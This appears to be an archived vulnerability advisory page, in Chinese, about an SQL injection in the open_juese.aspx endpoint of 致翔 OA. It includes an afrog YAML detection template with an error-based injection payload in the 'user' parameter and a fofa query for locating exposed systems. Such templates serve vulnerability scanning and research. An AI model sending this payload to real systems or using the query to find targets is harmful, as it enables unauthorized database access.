---
title: 'zhixiang-oa-open-juese-sqli: 致翔 OA 系统接口 open_juese 存在 SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 致翔OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zhixiang-oa-open-juese-sqli.yaml
biupoc_url: https://poc.biu.life/ti/NmsWneYBK6YNL3eiOxNRGf5jzSQw3oXXs0A1mluRhXAKQ77BzpFAzaQ3d0UvAq7vNHMaiBdtkNItZtSQFC583on3vNNe-OAhPL90okHw88aXUwzQmod_KbR81fk0NhpC4VcoGou15IX9tlmI8w
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E8%87%B4%E7%BF%94OA/%E8%87%B4%E7%BF%94OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3open_juese%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8502.html
- https://www.secevery.com/toBugInfo?id=1859890787385131010
- https://cn-sec.com/archives/3438374.html
- https://blog.csdn.net/2303_77176437/article/details/143507627
- https://vip.bdziyi.com/54467/
- https://cn-sec.com/archives/3465715.html
---

# zhixiang-oa-open-juese-sqli: 致翔 OA 系统接口 open_juese 存在 SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NmsWneYBK6YNL3eiOxNRGf5jzSQw3oXXs0A1mluRhXAKQ77BzpFAzaQ3d0UvAq7vNHMaiBdtkNItZtSQFC583on3vNNe-OAhPL90okHw88aXUwzQmod_KbR81fk0NhpC4VcoGou15IX9tlmI8w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：致翔OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致翔OA open_juese存在SQL注入漏洞，未经授权的攻击者可通过该漏洞获取数据库敏感信息。fofa: app="致翔软件-致翔OA"

## PoC

```yaml
id: zhixiang-oa-open-juese-sqli

info:
  name: 致翔 OA 系统接口 open_juese 存在 SQL 注入漏洞
  author: zan8in
  severity: high
  verified: false
  description: |
    致翔OA open_juese存在SQL注入漏洞，未经授权的攻击者可通过该漏洞获取数据库敏感信息。
    fofa: app="致翔软件-致翔OA"
  reference:
    - https://wiki.wy876.cn/#/./%E8%87%B4%E7%BF%94OA/%E8%87%B4%E7%BF%94OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3open_juese%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
  tags: zhixiang,oa,sqli
  created: 2024/12/06

set:
  randstr: randomLowercase(28)
  md5str: md5(randstr)
rules:
  r0:
    request:
      method: GET
      path: /OpenWindows/open_juese.aspx?key=1&name=1&user=-1)+and+1=user--+&requeststr=1
    expression: response.status == 500 && response.body.bcontains(b'nvarchar') && response.body.bcontains(b'[SqlException]')
expression: r0()
```

独立文件：[`pocs/2025/2025_zhixiang-oa-open-juese-sqli-致翔-oa-系统接口-open-juese-存在-sql-注入漏洞.yaml`](../../pocs/2025/2025_zhixiang-oa-open-juese-sqli-致翔-oa-系统接口-open-juese-存在-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zhixiang-oa-open-juese-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E8%87%B4%E7%BF%94OA/%E8%87%B4%E7%BF%94OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3open_juese%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8502.html
- https://www.secevery.com/toBugInfo?id=1859890787385131010
- https://cn-sec.com/archives/3438374.html
- https://blog.csdn.net/2303_77176437/article/details/143507627
- https://vip.bdziyi.com/54467/
- https://cn-sec.com/archives/3465715.html
